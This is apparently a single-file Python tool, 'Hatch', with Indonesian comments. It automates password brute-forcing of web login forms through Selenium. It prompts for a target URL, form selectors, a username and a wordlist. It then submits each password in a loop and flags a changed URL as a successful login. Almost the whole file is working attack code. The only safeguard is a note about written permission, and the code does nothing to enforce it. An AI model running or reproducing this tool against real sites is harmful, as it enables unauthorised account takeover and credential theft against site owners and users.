#!/usr/bin/env python3
"""
Hatch - Automated Web Login Brute-Force Tool (Pentest Edition, Single File)

Modernized & simplified version:
- Python 3
- Selenium 4 style
- Otomatis (tanpa argumen CLI): langsung wizard interaktif
- Untuk pentesting/audit pada sistem yang Anda miliki izin tertulis

Cara pakai (contoh):
    python3 hatch_fullpower.py

Alur:
    1. Minta URL target
    2. Cek URL bisa diakses
    3. Minta CSS selector untuk:
        - field username
        - field password
        - tombol login
    4. Minta username untuk brute-force
    5. Minta path wordlist
    6. Jalankan brute-force sampai:
        - wordlist habis, atau
        - Anda Ctrl+C, atau
        - deteksi login sukses (jika Anda aktifkan logiknya)
"""

import sys
import time as t
import requests

from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.common.exceptions import NoSuchElementException, WebDriverException

# ---------------------------------------------------------------------------
# KONFIGURASI DASAR
# ---------------------------------------------------------------------------

# Ubah path ChromeDriver sesuai lingkungan Anda
CHROME_DVR_DIR = r"C:\webdrivers\chromedriver.exe"

# Banner seperti di kode asli
banner = r'''
 | |  | |     | |     | | | |
| | __ | | | |  __  |/ ` | / |
' \ | |  | | (| | || (| | | | |
||  ||_,|___|| ||
[[-]]--> V.1.1 (Modernized Single-File)
[[-]]--> coded by Metachar & Matthew Guillen
[[-]]--> modernized & merged for pentest use
[[-]]--> Hatch Brute-Force tool
'''

# ---------------------------------------------------------------------------
# FUNGSI UTILITAS
# ---------------------------------------------------------------------------

def init_driver(headless: bool = False) -> webdriver.Chrome:
    """Inisialisasi Chrome WebDriver dengan beberapa opsi yang berguna untuk pentest brute-force."""
    options = webdriver.ChromeOptions()
    options.add_experimental_option('excludeSwitches', ['enable-logging'])
    options.add_argument("--disable-popup-blocking")
    options.add_argument("--disable-extensions")

    if headless:
        options.add_argument("--headless=new")

    try:
        driver = webdriver.Chrome(executable_path=CHROME_DVR_DIR, options=options)
        driver.set_page_load_timeout(30)
        return driver
    except WebDriverException as e:
        print(f"[[X]] Gagal inisialisasi ChromeDriver: {e}")
        print("     Pastikan path CHROME_DVR_DIR benar dan versi driver sesuai dengan versi Chrome.")
        sys.exit(1)


def check_website_exists(website: str) -> None:
    """Cek apakah website dapat diakses dengan HTTP GET sederhana."""
    sys.stdout.write('[[!]]Checking if website exists ')
    sys.stdout.flush()
    t.sleep(0.5)
    try:
        resp = requests.get(website, timeout=10)
        if resp.status_code == 200:
            print('[[OK]]')
        else:
            print('[[X]]')
            print(f'[[!]]Website returned status code {resp.status_code}. Lanjutkan hanya jika Anda yakin benar.')
    except KeyboardInterrupt:
        print('\n[[!]]User used Ctrl-C to exit.')
        sys.exit(0)
    except Exception as e:
        print('[[X]]')
        print(f'[[!]]Website could not be located or error occurred: {e}')
        print('[[!]]Make sure to include http:// or https://')
        sys.exit(1)


def ask_non_empty(prompt: str) -> str:
    """Minta input, pastikan tidak kosong."""
    while True:
        v = input(prompt).strip()
        if v:
            return v
        print("[[!]] Input tidak boleh kosong.")


# ---------------------------------------------------------------------------
# WIZARD: PENGAMBILAN INPUT
# ---------------------------------------------------------------------------

def wizard(driver: webdriver.Chrome):
    """Wizard interaktif: ambil semua data yang diperlukan lalu panggil brutes()."""
    print(banner)

    website = ask_non_empty('Enter a website: ')
    check_website_exists(website)

    username_selector = ask_non_empty('[~] Enter the Username CSS selector (e.g., #user or input[name="user"]): ')
    password_selector = ask_non_empty('[~] Enter the Password CSS selector: ')
    login_btn_selector = ask_non_empty('[~] Enter the Login Button CSS selector: ')
    username = ask_non_empty('[~] Enter the Username to brute-force: ')
    pass_list = ask_non_empty('[~] Enter path to a password list file: ')

    print("\n[[!]] Mulai brute-force. Tekan Ctrl+C untuk menghentikan kapan saja.\n")

    brutes(
        driver=driver,
        username=username,
        username_selector=username_selector,
        password_selector=password_selector,
        login_btn_selector=login_btn_selector,
        pass_list=pass_list,
        website=website,
    )


# ---------------------------------------------------------------------------
# FUNGSI BRUTE-FORCE
# ---------------------------------------------------------------------------

def brutes(driver: webdriver.Chrome,
           username: str,
           username_selector: str,
           password_selector: str,
           login_btn_selector: str,
           pass_list: str,
           website: str,
           delay_between_attempts: float = 1.0):
    """
    Jalankan brute-force terhadap form login.

    Catatan:
    - Deteksi 'login sukses' SENGAJA dibuat generik. Anda perlu menyesuaikan
      logiknya dengan target (cek redirect, cek elemen unik di dashboard, dsb.).
    """
    try:
        f = open(pass_list, 'r', encoding='utf-8', errors='ignore')
    except FileNotFoundError:
        print(f'[[X]] Password list file not found: {pass_list}')
        return
    except Exception as e:
        print(f'[[X]] Error opening password list: {e}')
        return

    last_password = None
    initial_url = website

    try:
        for line in f:
            password = line.strip()
            if not password:
                continue  # skip baris kosong

            last_password = password
            try:
                # Muat ulang halaman login
                driver.get(initial_url)
                t.sleep(delay_between_attempts)

                # Isi username
                user_field = driver.find_element(By.CSS_SELECTOR, username_selector)
                user_field.clear()
                user_field.send_keys(username)

                # Isi password
                pass_field = driver.find_element(By.CSS_SELECTOR, password_selector)
                pass_field.clear()
                pass_field.send_keys(password)

                # Klik tombol login
                login_btn = driver.find_element(By.CSS_SELECTOR, login_btn_selector)
                login_btn.click()

                # Tunggu untuk respon
                t.sleep(2)

                print('------------------------')
                print(f'Attempted Password: {password} for the Username: {username}')
                print('------------------------')

                # ------------------------------------------------------------------
                # DETEKSI LOGIN BERHASIL (HARUS ANDA SESUAIKAN DENGAN TARGET)
                # ------------------------------------------------------------------
                #
                # Contoh strategi sederhana:
                #  1) Jika URL berubah dari halaman login awal -> kemungkinan sukses.
                #  2) Jika tidak ada pesan error tertentu.
                #
                # Di sini hanya diberikan contoh minimal:
                success = False

                current_url = driver.current_url
                if current_url != initial_url:
                    # Bisa jadi login berhasil, tapi kadang form salah juga redirect.
                    # Di sinilah Anda perlu menyesuaikan.
                    success = True

                # Contoh lain (pseudo):
                # try:
                #     driver.find_element(By.CSS_SELECTOR, ".error-message")
                #     # Kalau ketemu, berarti login gagal
                #     success = False
                # except NoSuchElementException:
                #     # Tidak ada pesan error -> bisa indikasi sukses
                #     success = True

                if success:
                    print(f'\n[[OK]] Password FOUND: "{password}" for username "{username}"')
                    print('[[!]] Brute-force stopped due to success.')
                    return  # Keluar dari fungsi brutes()

            except NoSuchElementException:
                print('[[X]] One or more CSS selectors are invalid.')
                print('     Check username/password/login button selectors.')
                break
            except KeyboardInterrupt:
                print('\n[[!]] User used Ctrl-C to exit.')
                break
            except Exception as e:
                print(f'[[X]] Unexpected error while trying password "{password}": {e}')
                # Lanjut ke password berikutnya
                continue

    except KeyboardInterrupt:
        print('\n[[!]] User used Ctrl-C to exit.')
    finally:
        f.close()
        print('\nBRUTE FORCE ATTACK COMPLETE!')
        if last_password is not None:
            print(f'LAST PASSWORD ATTEMPT WAS: {last_password}')
        try:
            driver.quit()
        except Exception:
            pass


# ---------------------------------------------------------------------------
# MAIN
# ---------------------------------------------------------------------------

def main():
    # Ubah ke True jika Anda ingin mode headless secara default
    headless_default = False
    driver = init_driver(headless=headless_default)
    try:
        wizard(driver)
    finally:
        # Jika wizard/brutes sudah melakukan quit sendiri pada success/akhir,
        # pemanggilan ini akan aman karena dibungkus try/except di brutes.
        try:
            driver.quit()
        except Exception:
            pass


if __name__ == '__main__':
    main()
